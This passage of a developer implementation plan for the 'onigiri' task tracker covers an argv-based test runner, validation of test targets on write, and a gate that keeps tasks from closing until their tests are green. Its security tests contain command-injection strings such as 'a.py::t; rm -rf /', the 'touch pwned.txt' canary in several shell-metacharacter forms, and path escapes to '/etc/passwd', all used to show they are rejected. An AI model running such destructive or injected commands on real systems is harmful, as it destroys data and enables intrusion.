  - `runner.CommandError(ValueError)`
  - `runner.TARGET_SLOT: str = "{target}"`
  - `runner.MAX_OUTPUT: int = 20000`
  - `runner.TestRun(status: str, argv: tuple[str, ...], returncode: int | None, stdout: str, stderr: str, timed_out: bool, duration_s: float)` — frozen; `status` is `'green'` or `'red'`.
  - `runner.build_argv(template: str, target: str) -> list[str]`
  - `runner.run_test(repo_path: Path | str, template: str, target: str, *, timeout: int) -> TestRun`

`run_test` deliberately takes a path, a template string, and a timeout rather
than a `Repo` and a `RepoConfig`: it keeps `runner` importable from `items`
without a cycle, and makes it testable without touching the database. The
three-line call that fetches those from a repo lives in the CLI (Task 7).

- [ ] **Step 1: Write the failing tests**

`tests/test_runner_exec.py`:
```python
import json
import shlex
import sys
import time
from pathlib import Path

import pytest

from onigiri import runner

PY = shlex.quote(sys.executable)

# Writes its own argv (everything after the output filename) to argv.json.
ARGV_DUMP = (
    f"{PY} -c "
    + shlex.quote(
        "import sys, json, pathlib; "
        "pathlib.Path(sys.argv[1]).write_text(json.dumps(sys.argv[2:]))"
    )
    + " argv.json {target}"
)


# --- build_argv ------------------------------------------------------------

def test_build_argv_substitutes_the_target_element() -> None:
    argv = runner.build_argv("uv run pytest {target}", "tests/test_auth.py::test_login")
    assert argv == ["uv", "run", "pytest", "tests/test_auth.py::test_login"]


def test_build_argv_keeps_a_dangerous_target_as_one_element() -> None:
    nasty = "tests/test_auth.py::test_login; rm -rf /"
    argv = runner.build_argv("pytest {target}", nasty)
    assert argv == ["pytest", nasty]
    assert len(argv) == 2  # the target was never re-split


def test_build_argv_does_not_re_split_a_target_with_spaces() -> None:
    argv = runner.build_argv("jest -t {target}", "renders the login form")
    assert argv == ["jest", "-t", "renders the login form"]


def test_build_argv_replaces_every_target_slot() -> None:
    argv = runner.build_argv("cmd {target} --also {target}", "x")
    assert argv == ["cmd", "x", "--also", "x"]


def test_build_argv_rejects_a_template_with_no_target() -> None:
    with pytest.raises(runner.CommandError) as exc:
        runner.build_argv("uv run pytest", "tests/test_auth.py::test_login")
    message = str(exc.value)
    assert "{target}" in message
    assert "uv run pytest" in message


def test_build_argv_rejects_an_embedded_target_slot() -> None:
    # `--junitxml={target}` is one argv element after splitting, so substituting
    # it would mean string interpolation — exactly what this design forbids.
    with pytest.raises(runner.CommandError, match=r"standalone"):
        runner.build_argv("pytest --junitxml={target}", "x")


def test_build_argv_rejects_an_empty_template() -> None:
    with pytest.raises(runner.CommandError, match="empty"):
        runner.build_argv("   ", "x")


def test_build_argv_rejects_an_unparseable_template() -> None:
    with pytest.raises(runner.CommandError, match="could not be parsed"):
        runner.build_argv("pytest 'unbalanced {target}", "x")


# --- run_test --------------------------------------------------------------

def test_exit_zero_is_green(tmp_path: Path) -> None:
    run = runner.run_test(tmp_path, f"{PY} -c pass {{target}}", "ignored", timeout=30)
    assert run.status == "green"
    assert run.returncode == 0
    assert run.timed_out is False


def test_non_zero_exit_is_red(tmp_path: Path) -> None:
    template = f"{PY} -c " + shlex.quote("import sys; sys.exit(3)") + " {target}"
    run = runner.run_test(tmp_path, template, "ignored", timeout=30)
    assert run.status == "red"
    assert run.returncode == 3


def test_the_command_runs_in_the_repo_directory(tmp_path: Path) -> None:
    template = (
        f"{PY} -c "
        + shlex.quote("import pathlib; pathlib.Path('here.txt').write_text('x')")
        + " {target}"
    )
    runner.run_test(tmp_path, template, "ignored", timeout=30)
    assert (tmp_path / "here.txt").exists()


def test_output_is_captured(tmp_path: Path) -> None:
    template = f"{PY} -c " + shlex.quote("print('hello from the suite')") + " {target}"
    run = runner.run_test(tmp_path, template, "ignored", timeout=30)
    assert "hello from the suite" in run.stdout


def test_output_is_truncated(tmp_path: Path) -> None:
    template = (
        f"{PY} -c " + shlex.quote(f"print('x' * {runner.MAX_OUTPUT * 2})") + " {target}"
    )
    run = runner.run_test(tmp_path, template, "ignored", timeout=30)
    assert len(run.stdout) <= runner.MAX_OUTPUT + 200


# --- the security cases ----------------------------------------------------

def test_an_injected_target_reaching_the_runner_executes_nothing(tmp_path: Path) -> None:
    """The belt-and-braces case: validation is bypassed, the runner still holds.

    `validate_target` would have rejected this at write time. Suppose a future
    caller forgets to call it — the target must still land as one inert argv
    element, and the shell must never see it.
    """
    nasty = "tests/test_auth.py::test_login; touch pwned.txt"
    run = runner.run_test(tmp_path, ARGV_DUMP, nasty, timeout=30)

    assert run.status == "green"  # the dumper itself succeeded
    seen = json.loads((tmp_path / "argv.json").read_text())
    assert seen == [nasty], "the target must arrive as exactly one argv element"
    assert not (tmp_path / "pwned.txt").exists(), "the shell interpreted the target"


@pytest.mark.parametrize(
    "nasty",
    [
        "a.py::t; touch pwned.txt",
        "a.py::t && touch pwned.txt",
        "a.py::t | touch pwned.txt",
        "$(touch pwned.txt)",
        "`touch pwned.txt`",
        "a.py::t\ntouch pwned.txt",
        "*",
    ],
)
def test_no_metacharacter_form_ever_creates_the_canary(tmp_path: Path, nasty: str) -> None:
    run = runner.run_test(tmp_path, ARGV_DUMP, nasty, timeout=30)
    assert json.loads((tmp_path / "argv.json").read_text()) == [nasty]
    assert not (tmp_path / "pwned.txt").exists()
    assert run.status == "green"


def test_a_hung_process_is_killed_at_the_timeout_and_recorded_red(tmp_path: Path) -> None:
    template = f"{PY} -c " + shlex.quote("import time; time.sleep(60)") + " {target}"
    started = time.monotonic()
    run = runner.run_test(tmp_path, template, "ignored", timeout=1)
    elapsed = time.monotonic() - started

    assert run.timed_out is True
    assert run.status == "red"
    assert run.returncode is None
    assert "timed out after 1s" in run.stderr
    assert elapsed < 20, f"the runner did not return promptly ({elapsed:.1f}s)"


def test_a_missing_binary_is_red_not_a_traceback(tmp_path: Path) -> None:
    run = runner.run_test(tmp_path, "definitely-not-a-real-binary {target}", "x", timeout=30)
    assert run.status == "red"
    assert run.returncode is None
    assert "definitely-not-a-real-binary" in run.stderr


def test_run_test_never_uses_a_shell() -> None:
    source = Path(runner.__file__).read_text(encoding="utf-8")
    assert "shell=True" not in source
```

- [ ] **Step 2: Run the tests to verify they fail**

Run: `uv run pytest tests/test_runner_exec.py -v`
Expected: `AttributeError: module 'onigiri.runner' has no attribute 'build_argv'`.

- [ ] **Step 3: Extend the imports and constants in `src/onigiri/runner.py`**

Replace the import block with:

```python
from __future__ import annotations

import os
import re
import shlex
import signal
import subprocess
import time
from dataclasses import dataclass
from pathlib import Path

MAX_TARGET_LEN = 512
MAX_OUTPUT = 20000  # characters kept from each of stdout and stderr
TARGET_SLOT = "{target}"
```

- [ ] **Step 4: Append the execution layer to `src/onigiri/runner.py`**

```python
class CommandError(ValueError):
    """A command template from ``.onigiri.toml`` cannot be turned into an argv."""


@dataclass(frozen=True, slots=True)
class TestRun:
    """The outcome of one test execution. Nothing here is persisted directly;
    :func:`onigiri.items.record_test_result` decides what reaches the database.
    """

    status: str  # 'green' | 'red'
    argv: tuple[str, ...]
    returncode: int | None  # None when the process was killed or never started
    stdout: str
    stderr: str
    timed_out: bool
    duration_s: float


def build_argv(template: str, target: str) -> list[str]:
    """Turn a reviewed command template plus an untrusted target into an argv.

    The template is split with :func:`shlex.split`; the ``{target}`` **element**
    is then replaced with the literal target string. The target is substituted,
    never parsed — so a target containing ``;``, ``$()``, or spaces becomes one
    argv element that the test binary will simply fail to resolve.

    Raises:
        CommandError: the template is empty, unparseable, or has no standalone
            ``{target}`` element.
    """
    if not template.strip():
        raise CommandError("command template is empty")
    try:
        parts = shlex.split(template)
    except ValueError as exc:
        raise CommandError(f"command template {template!r} could not be parsed: {exc}") from exc
    if not parts:
        raise CommandError(f"command template {template!r} is empty after parsing")
    if TARGET_SLOT not in parts:
        embedded = " (found it inside another argument — it must stand alone)" if any(
            TARGET_SLOT in p for p in parts
        ) else ""
        raise CommandError(
            f"command template {template!r} has no standalone {TARGET_SLOT} element{embedded};"
            f" Onigiri substitutes an argv element, it does not interpolate strings"
        )
    return [target if p == TARGET_SLOT else p for p in parts]


def _clip(text: str) -> str:
    if len(text) <= MAX_OUTPUT:
        return text
    return text[:MAX_OUTPUT] + f"\n... [{len(text) - MAX_OUTPUT} more characters]"


def _kill_group(proc: subprocess.Popen[str]) -> None:
    """Kill the whole process group, not just the direct child.

    `uv run pytest` is two processes deep; killing only the child leaves the
    grandchild holding the pipe, and the follow-up communicate() then blocks
    forever. start_new_session put the child in its own group so this is safe.
    """
    try:
        os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
    except (ProcessLookupError, PermissionError, AttributeError, OSError):
        proc.kill()


def run_test(
    repo_path: Path | str, template: str, target: str, *, timeout: int
) -> TestRun:
    """Run one test and report green or red. Never raises for a test failure.

    Exit 0 is green; any other exit, a timeout, and a missing binary are all red.
    A timeout is red *and* observable via ``timed_out`` so the caller can record
    a distinct event.

    Raises:
        CommandError: the template cannot be turned into an argv. This is a
            configuration bug, not a test result, so it is not reported as red.
    """
    argv = build_argv(template, target)
    started = time.monotonic()
    try:
        # Popen rather than subprocess.run: run()'s timeout kills only the direct
        # child, and its internal communicate() then waits on a grandchild that
        # still holds the pipe. Own session + killpg is the version that returns.
        proc = subprocess.Popen(
            argv,
            cwd=str(repo_path),
            shell=False,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            start_new_session=True,
        )
    except OSError as exc:
        return TestRun(
            status="red",
            argv=tuple(argv),
            returncode=None,
            stdout="",
            stderr=f"could not run {argv[0]!r} in {repo_path}: {exc}",
            timed_out=False,
            duration_s=time.monotonic() - started,
        )

    timed_out = False
    try:
        out, err = proc.communicate(timeout=timeout)
    except subprocess.TimeoutExpired:
        timed_out = True
        _kill_group(proc)
        out, err = proc.communicate()
        err = f"{err}\ntimed out after {timeout}s and was killed"

    duration = time.monotonic() - started
    code = None if timed_out else proc.returncode
    return TestRun(
        status="green" if code == 0 else "red",
        argv=tuple(argv),
        returncode=code,
        stdout=_clip(out or ""),
        stderr=_clip(err or ""),
        timed_out=timed_out,
        duration_s=duration,
    )
```

- [ ] **Step 5: Run the tests to verify they pass**

Run: `uv run pytest tests/test_runner_exec.py -v`
Expected: all pass. The timeout test takes about one second, not sixty.

- [ ] **Step 6: Prove the injection case by hand**

Run:
```bash
cd /tmp && rm -rf oni-inject && mkdir oni-inject
cd /Users/tannerkunz/coding/onigiri
uv run python -c "
from onigiri import runner
r = runner.run_test('/tmp/oni-inject', 'ls {target}', 'a.py::t; touch pwned.txt', timeout=10)
print('argv:', r.argv)
print('status:', r.status)
"
ls /tmp/oni-inject
```
Expected: `argv:` shows exactly two elements, the second being the whole
`a.py::t; touch pwned.txt` string; `ls` lists nothing — no `pwned.txt`.

- [ ] **Step 7: Commit**

```bash
cd /Users/tannerkunz/coding/onigiri
git add src/onigiri/runner.py tests/test_runner_exec.py
git commit -m "feat: run one test with argv substitution, never a shell"
```

---

### Task 5: Write-time enforcement and the `collect` dry-run

Two layers. The **core** layer validates every target on every write, so no
caller — CLI, future UI, agent, or a `python -c` one-liner — can store an
unsafe one. The **CLI** layer additionally runs the repo's `collect` command
before writing, so a voice-memo typo fails while you are still looking at it
rather than silently at the Done gate three days later.

There is no new `collect_target` function: a dry-run is `run_test` with the
`collect` template. Same argv discipline, same timeout, same result type.

**Files:**
- Modify: `src/onigiri/items.py` — validate `test_target` in `create_item` and `update_item`
- Modify: `src/onigiri/cli.py` — `--repo` on `add`, a `_check_target` helper, wider exception handling
- Test: `tests/test_items_test_target.py`
- Test: `tests/test_cli.py` (append)

**Interfaces:**
- Consumes: `runner.validate_target`, `runner.TargetError`, `runner.run_test` (Tasks 3–4); `repos.require_repo`, `repos.load_config`, `repos.ConfigError` (Tasks 1–2).
- Produces:
  - `items.create_item(..., test_target=...)` and `items.update_item(..., test_target=...)` now raise `runner.TargetError` before writing anything.
  - `cli._check_target(conn: sqlite3.Connection, repo_ident: str | None, target: str) -> str | None` — returns a warning to print, or None.
  - `oni add --repo REPO --test TARGET`.

- [ ] **Step 1: Write the failing core tests**

`tests/test_items_test_target.py`:
```python
from pathlib import Path

import pytest

from onigiri import items, repos, runner


@pytest.fixture
def repo(conn, tmp_path: Path):
    d = tmp_path / "auth"
    (d / "tests").mkdir(parents=True)
    (d / "tests" / "test_auth.py").write_text("def test_login(): pass\n")
    return repos.add_repo(conn, d)


@pytest.fixture
def task(conn, repo):
    items.create_item(conn, kind="project", title="Auth", project_slug="AUTH")
    items.create_item(conn, kind="epic", title="v1", parent_key="AUTH")
    items.create_item(conn, kind="story", title="Login", parent_key="AUTH-1")
    it = items.create_item(conn, kind="task", title="Log in", parent_key="AUTH-2")
    return items.update_item(conn, it.key, repo_id=repo.id)


def test_create_item_rejects_a_chained_target(conn) -> None:
    with pytest.raises(runner.TargetError, match="shell metacharacter"):
        items.create_item(
            conn,
            kind="task",
            title="Log in",
            project_slug="AUTH",
            test_target="tests/test_auth.py::test_login; rm -rf /",
        )


def test_create_item_writes_nothing_when_the_target_is_rejected(conn) -> None:
    with pytest.raises(runner.TargetError):
        items.create_item(
            conn, kind="task", title="Log in", project_slug="AUTH",
            test_target="foo.py::t; rm -rf /",
        )
    assert conn.execute("SELECT count(*) c FROM item").fetchone()["c"] == 0
    assert conn.execute("SELECT count(*) c FROM event").fetchone()["c"] == 0


def test_update_item_rejects_a_chained_target(conn, task) -> None:
    with pytest.raises(runner.TargetError, match="shell metacharacter"):
        items.update_item(conn, task.key, test_target="foo.py::t; rm -rf /")


def test_update_item_writes_nothing_when_the_target_is_rejected(conn, task) -> None:
    before_events = conn.execute("SELECT count(*) c FROM event").fetchone()["c"]
    with pytest.raises(runner.TargetError):
        items.update_item(conn, task.key, test_target="foo.py::t; rm -rf /")
    after = items.require_item(conn, task.key)
    assert after.test_target is None
    assert conn.execute("SELECT count(*) c FROM event").fetchone()["c"] == before_events


def test_update_item_rejects_a_dot_dot_escape(conn, task) -> None:
    with pytest.raises(runner.TargetError, match=r"\.\."):
        items.update_item(conn, task.key, test_target="../../etc/passwd::test_x")


def test_update_item_rejects_a_target_outside_the_repo(conn, task) -> None:
    with pytest.raises(runner.TargetError, match="outside the repo"):
        items.update_item(conn, task.key, test_target="/etc/passwd::test_x")


def test_update_item_accepts_a_target_inside_the_repo(conn, task) -> None:
    it = items.update_item(conn, task.key, test_target="tests/test_auth.py::test_login")
    assert it.test_target == "tests/test_auth.py::test_login"


def test_containment_is_checked_against_a_repo_attached_in_the_same_call(
    conn, repo
) -> None:
    items.create_item(conn, kind="task", title="Loose", project_slug="INBOX")
    with pytest.raises(runner.TargetError, match="outside the repo"):
        items.update_item(
            conn, "INBOX-1", repo_id=repo.id, test_target="/etc/passwd::test_x"
        )


def test_an_item_with_no_repo_gets_syntax_checks_only(conn) -> None:
    items.create_item(conn, kind="task", title="Loose", project_slug="INBOX")
    # No repo attached, so containment cannot be checked — but syntax still is.
    it = items.update_item(conn, "INBOX-1", test_target="tests/test_x.py::test_y")
    assert it.test_target == "tests/test_x.py::test_y"
    with pytest.raises(runner.TargetError):
        items.update_item(conn, "INBOX-1", test_target="a.py::t; rm -rf /")
```

- [ ] **Step 2: Run the tests to verify they fail**

Run: `uv run pytest tests/test_items_test_target.py -v`
Expected: `Failed: DID NOT RAISE <class 'onigiri.runner.TargetError'>` on the first test.

- [ ] **Step 3: Add validation to `src/onigiri/items.py`**

Extend the import line:

```python
from onigiri import events, keys, runner
```

Add this private helper just below the `KINDS` constant:

```python
def _repo_path(conn: sqlite3.Connection, repo_id: int | None) -> str | None:
    """Filesystem path of the repo an item is attached to, if any.

    Raw SQL rather than importing :mod:`onigiri.repos`, which keeps the import
    graph one-way: items may import runner, nothing imports items.
    """
    if repo_id is None:
        return None
    row = conn.execute("SELECT path FROM repo WHERE id = ?", (repo_id,)).fetchone()
    return row["path"] if row else None
```

In `create_item`, add this immediately after the `if kind not in KINDS:` guard —
before `ts` is computed and long before the `INSERT`, so a rejection writes nothing:

```python
    if test_target is not None:
        # No repo is attached at creation, so this is the syntax half only.
        # `oni add --repo` runs the containment half in the CLI first, and
        # update_item runs it on every later write.
        runner.validate_target(test_target)
```

In `update_item`, add this immediately after the `if not changes: return before`
guard and before the `assignments` line:

```python
    if "test_target" in changes:
        # Use the repo being attached in this same call, if there is one.
        effective_repo_id = changes.get("repo_id", before.repo_id)
        runner.validate_target(
            changes["test_target"], _repo_path(conn, effective_repo_id)
        )
```

- [ ] **Step 4: Run the tests to verify they pass**

Run: `uv run pytest tests/test_items_test_target.py -v`
Expected: all 9 pass.

- [ ] **Step 5: Add the collect dry-run to `src/onigiri/cli.py`**

Extend the import line:

```python
from onigiri import config, db, docs, items, links, query, repos, runner, search
```

Add the helper below `_repo_line`:

```python
def _check_target(
    conn: sqlite3.Connection, repo_ident: str | None, target: str
) -> str | None:
    """Validate a target before it is written, running the repo's dry-run.

    Returns:
        A warning to print to stderr, or None when the target was fully checked.

    Raises:
        runner.TargetError: the target is unsafe or escapes the repo.
        ValueError: the repo's ``collect`` command says no such test exists.
        repos.ConfigError: the repo has no readable ``.onigiri.toml``.
        KeyError: ``repo_ident`` matches no registered repo.
    """
    if repo_ident is None:
        runner.validate_target(target)
        return f"{target!r} stored without a repo — containment unchecked"

    repo = repos.require_repo(conn, repo_ident)
    runner.validate_target(target, repo.path)
    cfg = repos.load_config(repo)
    if not cfg.collect:
        return (
            f"repo {repo.identity} has no [commands].collect;"
            f" {target!r} stored unvalidated"
        )
    run = runner.run_test(repo.path, cfg.collect, target, timeout=cfg.timeout)
    if run.status != "green":
        detail = (run.stderr or run.stdout).strip().splitlines()
        tail = detail[-1] if detail else "no output"
        raise ValueError(f"collect found no test {target!r} in {repo.identity}: {tail}")
    return None
```

In `_build_parser`, add `--repo` to the `add` subparser, right after `--parent`:

```python
    add.add_argument("--repo", help="registered repo this item's test lives in")
```

and to the `set` subparser, right after `--test-target`:

```python
    st.add_argument("--repo", help="attach this item to a registered repo")
```

Replace the `case "add":` body in `_dispatch` with:

```python
        case "add":
            warning = None
            repo_row = repos.require_repo(conn, args.repo) if args.repo else None
            if args.test:
                warning = _check_target(conn, args.repo, args.test)
            it = items.create_item(
                conn, kind=args.kind, title=args.title, parent_key=args.parent,
                project_slug=args.slug, body=args.body, type=args.type,
                test_target=args.test, due=args.due, priority=args.priority,
                actor=args.actor,
            )
            if repo_row is not None:
                it = items.update_item(conn, it.key, repo_id=repo_row.id,
                                       actor=args.actor)
            if warning:
                print(f"warning: {warning}", file=sys.stderr)
            _emit(_d(it), j, _line(it))
```

Replace the `case "set":` body with:

```python
        case "set":
            warning = None
            repo_id = repos.require_repo(conn, args.repo).id if args.repo else None
            if args.test_target:
                warning = _check_target(conn, args.repo or args.key, args.test_target)
            it = items.update_item(
                conn, args.key, title=args.title, body=args.body, status=args.status,
                priority=args.priority, test_target=args.test_target, due=args.due,
                repo_id=repo_id, actor=args.actor,
            )
            if warning:
                print(f"warning: {warning}", file=sys.stderr)
            _emit(_d(it), j, _line(it))
```

- [ ] **Step 6: Widen `cli.main`'s exception handling**

`repos.ConfigError` is not a `ValueError`, so without this an unreadable config
prints a traceback instead of an error line. Replace the `except` clause in
`main`:

```python
    except (KeyError, ValueError, sqlite3.IntegrityError, repos.ConfigError) as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2
```

`runner.TargetError` and `runner.CommandError` are both `ValueError` subclasses
and are already covered.

- [ ] **Step 7: Write the CLI tests**

Append to `tests/test_cli.py`:

```python
CONFIG_OK = """\
[commands]
test    = "%(py)s -c pass {target}"
collect = "%(py)s -c pass {target}"
"""

CONFIG_COLLECT_FAILS = """\
[commands]
test    = "%(py)s -c pass {target}"
collect = "%(py)s -c 'import sys; sys.exit(4)' {target}"
"""


@pytest.fixture
def managed(tmp_path):
    import shlex
    import sys
    d = tmp_path / "auth"
    (d / "tests").mkdir(parents=True)
    (d / "tests" / "test_auth.py").write_text("def test_login(): pass\n")

    def configure(template: str) -> None:
        (d / ".onigiri.toml").write_text(
            template % {"py": shlex.quote(sys.executable)}, encoding="utf-8"
        )

    configure(CONFIG_OK)
    return d, configure


def test_add_with_a_chained_target_exits_2_and_creates_nothing(home, capsys, managed):
    d, _ = managed
    run("repo", "add", str(d))
    capsys.readouterr()
    assert run("add", "--kind", "task", "--title", "X", "--slug", "AUTH",
               "--repo", str(d), "--test", "tests/test_auth.py::t; rm -rf /") == 2
    assert "shell metacharacter" in capsys.readouterr().err
    assert run("ls", "--json") == 0
    assert json.loads(capsys.readouterr().out) == []


def test_add_with_a_good_target_passes_collect(home, capsys, managed):
    d, _ = managed
    run("repo", "add", str(d))
    capsys.readouterr()
    assert run("add", "--kind", "task", "--title", "X", "--slug", "AUTH",
               "--repo", str(d), "--test", "tests/test_auth.py::test_login") == 0


def test_add_fails_synchronously_when_collect_rejects_the_target(home, capsys, managed):
    d, configure = managed
    run("repo", "add", str(d))
    configure(CONFIG_COLLECT_FAILS)
    capsys.readouterr()
    assert run("add", "--kind", "task", "--title", "X", "--slug", "AUTH",
               "--repo", str(d), "--test", "tests/test_typo.py::test_lgoin") == 2
    assert "collect found no test" in capsys.readouterr().err


def test_add_warns_when_the_repo_has_no_collect_command(home, capsys, managed):
    d, configure = managed
    run("repo", "add", str(d))
    configure('[commands]\ntest = "true {target}"\n')
    capsys.readouterr()
    assert run("add", "--kind", "task", "--title", "X", "--slug", "AUTH",
               "--repo", str(d), "--test", "tests/test_auth.py::test_login") == 0
    assert "no [commands].collect" in capsys.readouterr().err


def test_add_with_a_missing_config_exits_2_naming_the_file(home, capsys, tmp_path):
    d = tmp_path / "bare"
    d.mkdir()
    run("repo", "add", str(d))
    capsys.readouterr()
    assert run("add", "--kind", "task", "--title", "X", "--slug", "AUTH",
               "--repo", str(d), "--test", "tests/test_x.py::test_y") == 2
    assert ".onigiri.toml" in capsys.readouterr().err
```

- [ ] **Step 8: Run the full suite**

Run: `uv run pytest -v`
Expected: all pass.

- [ ] **Step 9: Commit**

```bash
cd /Users/tannerkunz/coding/onigiri
git add src/onigiri/items.py src/onigiri/cli.py \
        tests/test_items_test_target.py tests/test_cli.py
git commit -m "feat: validate test targets on write and dry-run them with collect"
```

---

### Task 6: The Done gate

The product's whole thesis in about twenty lines: a task is not done because
someone said so, it is done because its test is green.

**One enforcement point.** The gate goes inside the existing
`items.update_item`, not in `cli.py` and again in the future web UI. Every
status change already funnels through that function — the CLI's `set`, the
voice-capture path, `sync-ci`, and anything an agent writes — so a check placed
there cannot be routed around. A second copy in the CLI would be a second copy
to forget to update.

**Files:**
- Modify: `src/onigiri/items.py` — add `DoneGateError` and `_check_done_gate`; `update_item` gains `force` and `reason`
- Modify: `src/onigiri/cli.py` — `--force` and `--reason` on `set`, and catch `DoneGateError`
- Test: `tests/test_done_gate.py`
- Test: `tests/test_cli.py` (append)

**Interfaces:**
- Consumes: `items.update_item`, `events.record` (Plan 1); `runner.validate_target` (Task 5).
- Produces:
  - `items.DoneGateError(Exception)`
  - `items.update_item(..., force: bool = False, reason: str | None = None) -> Item`
  - A `done_forced` event whose `old` is the test status at override time and whose `new` is the reason.

- [ ] **Step 1: Write the failing tests**

`tests/test_done_gate.py`:
```python
import pytest

from onigiri import items


@pytest.fixture
def task(conn):
    items.create_item(conn, kind="project", title="Auth", project_slug="AUTH")
    items.create_item(conn, kind="epic", title="v1", parent_key="AUTH")
    items.create_item(conn, kind="story", title="Login", parent_key="AUTH-1")
    return items.create_item(conn, kind="task", title="Log in", parent_key="AUTH-2")


def test_a_task_with_no_test_cannot_be_done(conn, task) -> None:
    with pytest.raises(items.DoneGateError) as exc:
        items.update_item(conn, task.key, status="done")
    message = str(exc.value)
    assert task.key in message
    assert "oni test" in message


def test_a_red_task_cannot_be_done(conn, task) -> None:
    items.update_item(conn, task.key, test_status="red")
    with pytest.raises(items.DoneGateError, match="red"):
        items.update_item(conn, task.key, status="done")


def test_a_green_task_can_be_done(conn, task) -> None:
    items.update_item(conn, task.key, test_status="green")
    it = items.update_item(conn, task.key, status="done")
    assert it.status == "done"
    assert it.done_at is not None


def test_a_refused_transition_changes_nothing(conn, task) -> None:
    before_events = conn.execute("SELECT count(*) c FROM event").fetchone()["c"]
    with pytest.raises(items.DoneGateError):
        items.update_item(conn, task.key, status="done", title="Renamed")
    after = items.require_item(conn, task.key)
    assert after.status == "backlog"
    assert after.title == "Log in"  # the co-submitted title change did not land
    assert after.done_at is None
    assert conn.execute("SELECT count(*) c FROM event").fetchone()["c"] == before_events


# AUTH is the project, AUTH-1 the epic, AUTH-2 the story, AUTH-3 the task.
@pytest.mark.parametrize("key", ["AUTH", "AUTH-1", "AUTH-2"])
def test_only_tasks_are_gated(conn, task, key: str) -> None:
    it = items.update_item(conn, key, status="done")
    assert it.status == "done"


def test_dropping_a_red_task_is_not_gated(conn, task) -> None:
    it = items.update_item(conn, task.key, status="dropped")
    assert it.status == "dropped"


def test_force_without_a_reason_is_refused(conn, task) -> None:
    with pytest.raises(items.DoneGateError, match="reason"):
        items.update_item(conn, task.key, status="done", force=True)


def test_force_with_a_blank_reason_is_refused(conn, task) -> None:
    with pytest.raises(items.DoneGateError, match="reason"):
        items.update_item(conn, task.key, status="done", force=True, reason="   ")


def test_force_with_a_reason_is_allowed_and_recorded(conn, task) -> None:
    it = items.update_item(
        conn, task.key, status="done", force=True,
        reason="flaky CI runner, verified by hand", actor="agent:claude",
    )
    assert it.status == "done"
    row = conn.execute(
        "SELECT old, new, actor FROM event WHERE item_key = ? AND field = 'done_forced'",
        (task.key,),
    ).fetchone()
    assert row["old"] == "none"
    assert row["new"] == "flaky CI runner, verified by hand"
    assert row["actor"] == "agent:claude"


def test_force_on_a_green_task_records_no_override(conn, task) -> None:
    items.update_item(conn, task.key, test_status="green")
    items.update_item(conn, task.key, status="done", force=True, reason="belt and braces")
    row = conn.execute(
        "SELECT 1 FROM event WHERE item_key = ? AND field = 'done_forced'", (task.key,)
    ).fetchone()
    assert row is None


def test_turning_green_in_the_same_call_does_not_open_the_gate(conn, task) -> None:
    """A green recorded in the same breath as `done` is not evidence.

    The gate reads the *stored* test status, so an agent must record a real run
    first, in its own call, before it can close the task.
    """
    with pytest.raises(items.DoneGateError):
        items.update_item(conn, task.key, status="done", test_status="green")


def test_editing_an_already_done_task_does_not_re_trigger_the_gate(conn, task) -> None:
    items.update_item(conn, task.key, test_status="green")
    items.update_item(conn, task.key, status="done")
    items.update_item(conn, task.key, test_status="red")
    it = items.update_item(conn, task.key, title="Log in, properly")
    assert it.title == "Log in, properly" and it.status == "done"
```

- [ ] **Step 2: Run the tests to verify they fail**

Run: `uv run pytest tests/test_done_gate.py -v`
Expected: `AttributeError: module 'onigiri.items' has no attribute 'DoneGateError'`.

- [ ] **Step 3: Add the gate to `src/onigiri/items.py`**

Add the exception and the check just above `def update_item`:

```python
class DoneGateError(Exception):
    """A task was told to be done while its test was not green.

    The one rule Onigiri exists to enforce. Raised from
    :func:`update_item` — the single place any status change passes through —
    so the CLI, the web UI, and any agent all hit the same wall.
    """


def _check_done_gate(item: Item, *, force: bool, reason: str | None) -> str | None:
    """Decide whether ``item`` may become done.

    Returns:
        The override reason when the gate was forced open, else None. A non-None
        return means the caller must record a ``done_forced`` event.

    Raises:
        DoneGateError: the task is not green and was not forced with a reason.
    """
    if item.kind != "task" or item.test_status == "green":
        return None
    if not force:
        raise DoneGateError(
            f"{item.key} is a task with test_status={item.test_status!r};"
            f" run `oni test {item.key}` until it is green,"
            f" or override with --force --reason '...'"
        )
    if not (reason or "").strip():
        raise DoneGateError(
            f"forcing {item.key} done past a {item.test_status!r} test requires"
            f" --reason; overrides are recorded and show up in the digest"
        )
    return reason.strip()
```

Add the two keyword parameters to `update_item`'s signature, just before `actor`:

```python
    due: str | None = None,
    force: bool = False,
    reason: str | None = None,
    actor: str = "human",
    at: str | None = None,
) -> Item:
```

Extend `update_item`'s docstring `Raises:` block:

```python
    Raises:
        KeyError: no such item.
        DoneGateError: ``status='done'`` on a task whose test is not green.
        runner.TargetError: ``test_target`` is unsafe or escapes the repo.
        sqlite3.IntegrityError: a value violates a CHECK constraint.
```

Add the gate call immediately after the `test_target` validation added in Task 5,
still before the `assignments` line so a refusal writes nothing:

```python
    forced_reason: str | None = None
    if changes.get("status") == "done":
        # `before`, not the proposed changes: a green submitted in the same call
        # as `done` is not evidence that a test was ever run.
        forced_reason = _check_done_gate(before, force=force, reason=reason)
```

Add the override event immediately after the existing per-field event loop and
before `conn.commit()`, so the row and its event land together:

```python
    if forced_reason is not None:
        events.record(
            conn, field="done_forced", old=before.test_status, new=forced_reason,
            item_key=key, actor=actor, at=ts,
        )
```

- [ ] **Step 4: Run the tests to verify they pass**

Run: `uv run pytest tests/test_done_gate.py -v`
Expected: all pass (15 cases — `test_only_tasks_are_gated` is parametrized three ways).

- [ ] **Step 5: Expose the override in `src/onigiri/cli.py`**

Add two flags to the `set` subparser in `_build_parser`, after `--repo`:

```python
    st.add_argument("--force", action="store_true",
                    help="close a task whose test is not green (requires --reason)")
    st.add_argument("--reason", help="why the test gate was overridden")
```

Pass them through in the `case "set":` body — the full body, replacing the one
from Task 5:

```python
        case "set":
            warning = None
            repo_id = repos.require_repo(conn, args.repo).id if args.repo else None
            if args.test_target:
                warning = _check_target(conn, args.repo or args.key, args.test_target)
            it = items.update_item(
                conn, args.key, title=args.title, body=args.body, status=args.status,
                priority=args.priority, test_target=args.test_target, due=args.due,
                repo_id=repo_id, force=args.force, reason=args.reason,
                actor=args.actor,
            )
            if warning:
                print(f"warning: {warning}", file=sys.stderr)
            _emit(_d(it), j, _line(it))
```

Add `items.DoneGateError` to the `except` clause in `main` — it is deliberately
not a `ValueError`, so it must be named:

```python
    except (KeyError, ValueError, sqlite3.IntegrityError,
            repos.ConfigError, items.DoneGateError) as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2
```

